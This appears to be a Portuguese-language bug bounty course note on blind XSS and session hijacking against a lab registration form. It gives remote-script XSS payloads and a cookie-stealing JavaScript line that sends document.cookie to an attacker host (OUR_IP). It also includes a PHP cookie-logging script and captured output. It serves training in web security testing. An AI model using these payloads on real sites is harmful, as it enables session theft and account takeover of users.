---
tipo: curso
notion_id: 1c3b843c69aa81bdb405c17379bfbb02
fonte_url: https://app.notion.com/p/1c3b843c69aa81bdb405c17379bfbb02
titulo_original: Session Hijacking
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- Cross-Site Scripting (XSS)
- XSS Notes
tags_originais:
- XSS Attacks
ultima_edicao_origem: '2025-03-27T17:42:03.387Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- tema/seguranca-web
- estudo/aula
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/Cross-Site Scripting (XSS)/XSS Notes/Session Hijacking 1c3b843c69aa81bdb405c17379bfbb02.md
cobertura_conteudo: completa
responsavel: gds_area_14
estado_pendencia: sem_pendencias_identificadas
pendencias: []
areas_de_origem:
- 08 - Segurança de aplicações e produtos
papel_estudo: aula
curso: Bug Bounty Course
modulo: Cross-Site Scripting (XSS)
areas_relacionadas:
- area/seguranca-de-aplicacoes-e-produtos
---
# Session Hijacking

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#Cross-Site Scripting (XSS)|Bug Bounty Course]]  ·  [[08 - Segurança de aplicações e produtos/Mapa - Segurança de aplicações e produtos|Segurança de aplicações e produtos]]

Tags: XSS Attacks
Página: 8

## Aplicações Web Modernas e Seqüestro de Sessão

Aplicações web modernas utilizam cookies para manter a sessão de um usuário através de diferentes sessões de navegação. Isso permite que o usuário faça login uma vez e mantenha sua sessão ativa mesmo que visite o mesmo site em outra hora ou data. No entanto, se um usuário malicioso obtiver os dados do cookie do navegador da vítima, ele poderá acessar a conta da vítima sem conhecer suas credenciais.

Com a capacidade de executar código JavaScript no navegador da vítima, podemos coletar seus cookies e enviá-los para nosso servidor, possibilitando o sequestro de sua sessão por meio de um ataque de Hijacking de Sessão (ou Roubo de Cookie).

### Detecção de XSS Cega

Normalmente, iniciamos ataques XSS tentando descobrir se e onde existe uma vulnerabilidade XSS. No entanto, neste exercício, lidaremos com uma vulnerabilidade de XSS Cega, que ocorre quando a vulnerabilidade é acionada em uma página à qual não temos acesso, geralmente acessível apenas por certos usuários (por exemplo, administradores). Exemplos incluem:

- Formulários de Contato
- Avaliações
- Detalhes do Usuário
- Tickets de Suporte
- Cabeçalho HTTP User-Agent

Vamos executar um teste na aplicação web em `/hijacking` no servidor. Vemos uma página de Registro de Usuário com vários campos, então vamos submeter um usuário de teste para ver como o formulário lida com os dados:

![[99 - Anexos/GDS Defence/attachments/34cfc1d0-90fc-49fb-8f19-8b534b4e6e3a/Untitled.png]]

After submitting the form, we receive a message:

![[99 - Anexos/GDS Defence/attachments/b4d491be-1662-4064-8872-cee7aab99bc8/Untitled.png]]

Isso indica que não veremos como nossa entrada será tratada ou exibida, pois ela aparece apenas para o administrador em um painel ao qual não temos acesso. Para detectar uma vulnerabilidade XSS sem ver a saída, podemos usar uma payload JavaScript que envia uma requisição HTTP de volta para nosso servidor. Se o código JavaScript for executado, receberemos uma resposta, indicando que a página é vulnerável.

No entanto, surgem duas questões:

1. Como identificar o campo específico que é vulnerável?
2. Como determinar a payload XSS adequada?

### Carregando um Script Remoto

Podemos escrever código JavaScript dentro de tags `<script>` ou incluir um script remoto via URL:

```html
<script src="http://OUR_IP/script.js"></script>
```

Podemos alterar o nome do script solicitado para o nome do campo que estamos injetando, permitindo-nos identificar o campo de entrada vulnerável quando nosso servidor receber uma requisição:

```html
<script src="http://OUR_IP/username"></script>
```

Testar várias payloads com carregamento de script remoto pode nos ajudar a encontrar o campo de entrada vulnerável. Aqui estão alguns exemplos do PayloadsAllTheThings:

```html
<script src=http://OUR_IP></script>
'><script src=http://OUR_IP></script>
"><script src=http://OUR_IP></script>
javascript:eval('var a=document.createElement(\'script\');a.src=\'http://OUR_IP\';document.body.appendChild(a)')
<script>function b(){eval(this.responseText)};a=new XMLHttpRequest();a.addEventListener("load", b);a.open("GET", "//OUR_IP");a.send();</script>
<script>$.getScript("http://OUR_IP")</script>
```

Iniciando um listener em nossa VM usando netcat ou PHP:

```bash
mkdir /tmp/tmpserver
cd /tmp/tmpserver
sudo php -S 0.0.0.0:80
```

Podemos testar payloads injetando-as em vários campos, como:

```html
<script src=http://OUR_IP/fullname></script>
<script src=http://OUR_IP/username></script>
```

### Seqüestro de Sessão

Depois de encontrar uma payload XSS funcional e identificar o campo de entrada vulnerável, podemos realizar um ataque de Seqüestro de Sessão. Usamos uma payload JavaScript para capturar o cookie da sessão e enviá-lo para nós:

```jsx
new Image().src='http://OUR_IP/index.php?c='+document.cookie;
```

Escrevemos a payload JavaScript em `script.js`, que será hospedado em nossa VM:

```jsx
new Image().src='http://OUR_IP/index.php?c='+document.cookie;
```

Atualize a payload XSS para usar `script.js`:

```html
<script src=http://OUR_IP/script.js></script>
```

Prepare um script PHP para capturar os cookies:

```php
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>
```

Inicie o servidor PHP e espere a vítima visitar a página vulnerável e acionar nossa payload XSS. Quando isso acontecer, receberemos o valor do cookie:

```bash
10.10.10.10:52798 [200]: /script.js
10.10.10.10:52799 [200]: /index.php?c=cookie=f904f93c949d19d870911bf8b05fe7b2
```

![[99 - Anexos/GDS Defence/attachments/416629bf-3109-4d01-8500-17045af2d8bb/Untitled.png]]

Podemos usar o cookie roubado na página de login para acessar a conta da vítima adicionando o cookie na seção de armazenamento das Ferramentas de Desenvolvedor.

### Conclusão

Ao explorar uma vulnerabilidade de XSS Cega, podemos injetar um script para roubar cookies de sessão e realizar o sequestro de sessão, obtendo acesso não autorizado a contas de usuários sem precisar de suas credenciais. Isso demonstra a importância de proteger aplicações web contra vulnerabilidades XSS para proteger os dados dos usuários e manter a integridade das sessões dos usuários.
